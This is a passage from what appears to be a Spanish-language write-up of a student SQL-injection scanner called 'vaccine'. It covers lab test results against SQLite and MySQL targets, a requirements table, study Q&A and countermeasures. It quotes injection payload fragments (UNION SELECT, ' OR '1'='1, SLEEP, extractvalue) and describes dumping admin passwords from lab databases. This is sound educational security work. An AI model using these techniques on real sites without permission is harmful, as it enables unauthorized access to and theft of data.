- SQLite (GET): sale de 0, motor SQLite, error + booleana + UNION, encuentra la
  tabla `users` y **saca la contraseña de `admin`**; el fichero de resultados
  se crea, es JSON válido, marca `"vulnerable": true` y guarda el *payload*
  real de UNION (`id=-1 UNION SELECT ... qZx0qZx ...`).
- MySQL (GET): motor MySQL, **temporal** a ciegas, y la contraseña del admin.
- POST (login SQLite): la **booleana** detecta `password`; un campo que el
  login ignora (`remember=1`) no se marca (salida 2).
- Login MySQL solo por `username` (sin UNION, todo por `extractvalue`): tablas
  bien separadas (`products, users`), columnas de `users`, la contraseña del
  admin y la última fila (`bob@shop.local`), muy por detrás del carácter 32.
- Parámetro no inyectable (`?foo=1`): "no injection found" y salida 2.
- Bonus: `--user-agent` sigue funcionando; el fichero por defecto se crea; el
  fichero guarda **histórico** (dos ejecuciones → dos entradas).

Cada arreglo de la sección 7 tiene su prueba, y cada una se ha visto fallar:
con el `vaccine` anterior copiado al contenedor, el mismo `tools/test.sh` da
`29 passed, 8 failed` (justo las 8 comprobaciones nuevas de opciones, *payload*
de UNION, booleana en el login y extracción por `username`). Con el actual
(se filtran las líneas de las comprobaciones; el resto es la salida de cada
escaneo):

```
$ make test 2>&1 | grep -E '^(==|  PASS|  FAIL|[0-9]+ passed)'
== setup
  PASS  scanner reaches the web target
== options and errors
  PASS  -V shows the version
  PASS  a non-http URL is refused
  PASS  a URL without parameters is refused
  PASS  POST without --data is refused
  PASS  -X PUT is refused with exit 1
  PASS  an unknown option exits 1, not 2
== SQLite target (GET, numeric)
  PASS  injection reported (exit 0)
  PASS  engine detected as SQLite
  PASS  error-based detected
  PASS  boolean-based detected
  PASS  UNION-based detected
  PASS  tables found (users)
  PASS  admin password dumped
  PASS  storage file created
  PASS  storage file is valid JSON
  PASS  storage marks it vulnerable
  PASS  storage keeps the real UNION payload
== MySQL target (GET, numeric, time-based)
  PASS  injection reported (exit 0)
  PASS  engine detected as MySQL
  PASS  time-based blind detected
  PASS  admin password dumped
== POST login (SQLite, string context)
  PASS  POST injection reported (exit 0)
  PASS  a POST parameter is flagged
  PASS  boolean-based detects the login
  PASS  an ignored POST field is not flagged (exit 2)
== MySQL login via username (no UNION: error-based extraction)
  PASS  injection reported (exit 0)
  PASS  no UNION on username
  PASS  tables split correctly
  PASS  users columns listed
  PASS  admin password dumped
  PASS  last row read (dump past 32 chars)
== a non-injectable parameter
  PASS  no injection found (exit 2)
  PASS  reported as not vulnerable
== bonus
  PASS  custom --user-agent still works
  PASS  default storage file is created
  PASS  storage keeps a history (2 runs)
37 passed, 0 failed.
```

## Resumen: requisitos y cómo se cumplen

| Requisito | Cómo |
|---|---|
| `vaccine [-oX] URL` | `argparse`: `-o` fichero de datos, `-X` método. |
| GET y POST | GET usa los parámetros de la query; POST, los de `--data`. |
| Fichero de almacenamiento, creado en la 1ª ejecución | `-o` o `vaccine_results.json`; cada ejecución se **añade** (JSON). |
| ≥ 2 técnicas | Cuatro: error, booleana a ciegas, UNION y temporal a ciegas (esta, solo MySQL). |
| ≥ 2 motores | MySQL y SQLite: detección y extracción. PostgreSQL, SQL Server y Oracle: solo se reconocen por el error (sin probar aquí). |
| Si es vulnerable: parámetros, payload, bases, tablas, columnas, dump | Se imprime y se guarda en el fichero (el *payload* real de cada técnica; el volcado completo también por `extractvalue`, a trozos en hexadecimal). |
| Sin librerías que automaticen inyección | Solo biblioteca estándar; los payloads se construyen a mano. `PyMySQL` lo usa el **objetivo**, no la herramienta. |
| README y pruebas | `README.md` y `make test`. |

## Preguntas clave

| Pregunta | Respuesta corta |
|---|---|
| ¿Qué es una inyección SQL? | Meter SQL propio en una consulta porque la entrada se concatena sin tratarla como dato. |
| ¿Cómo la evitas? | Consultas parametrizadas (prepared statements) y no enseñar errores. |
| ¿Qué es lo primero que pruebas? | Una comilla: si rompe la página, la entrada llega al SQL; el error dice el motor. |
| ¿Cómo sabes si es número o cadena? | `1 OR 1=1` sin comillas funciona en numérico; en cadena hay que cerrar la comilla (`' OR '1'='1`). |
| ¿Diferencia entre booleana y temporal? | La booleana mira si la página cambia; la temporal, si tarda. Las dos son "a ciegas" (sin ver datos). |
| ¿Qué es UNION-based? | Añadir un `UNION SELECT` para que la consulta devuelva datos tuyos en las columnas que se pintan. |
| ¿Para qué el `ORDER BY`? | Para contar las columnas: el `UNION` necesita el mismo número. |
| ¿Por qué `-1` en el UNION? | Para que la fila original no exista y la primera (o única) fila sea la tuya. |
| ¿Por qué `GROUP_CONCAT`? | Para traer muchas filas/columnas en una sola celda reflejada. |
| ¿Por qué `table_schema=database()`? | En MySQL hay otras tablas con el mismo nombre (`performance_schema.users`). |
| ¿Por qué nombres en hex? | En MySQL `0x...` es una cadena sin comillas: el payload no depende de que se acepten. |
| ¿Y si no hay error ni cambio visible? | Queda la temporal (`SLEEP`): a ciegas del todo. |
| ¿Usaste sqlmap? | No: lo prohíbe el enunciado. Todo a mano con `urllib`. |

---

## Para qué sirve en el mundo real

**Caso de uso.** La **inyección SQL** es una de las vulnerabilidades web más
críticas (OWASP Top 10). Esta herramienta detecta y explota el fallo desde una
URL: es, a pequeña escala, lo que hacen `sqlmap` y los auditores web (*DAST*).

**Quién la usa.** *Pentesters* web, cazadores de *bug bounty*, equipos de
AppSec y desarrolladores que quieren entender el fallo para prevenirlo.

**Dónde SÍ y dónde NO.** Sí: aplicaciones propias o con permiso explícito (*bug
bounty* dentro de alcance, *pentest* contratado). No: webs ajenas sin permiso —
es un delito.

**Contramedida.** Consultas parametrizadas / *prepared statements*, un ORM,
validación de entrada, principio de **mínimo privilegio** en la cuenta de base
de datos y un WAF como capa extra.

**Por qué importa aprenderlo.** Entender el ataque es la forma más rápida de
aprender a escribir código que no lo sufra (parametrizar en vez de concatenar):
es, literalmente, el porqué del nombre *Vaccine*.
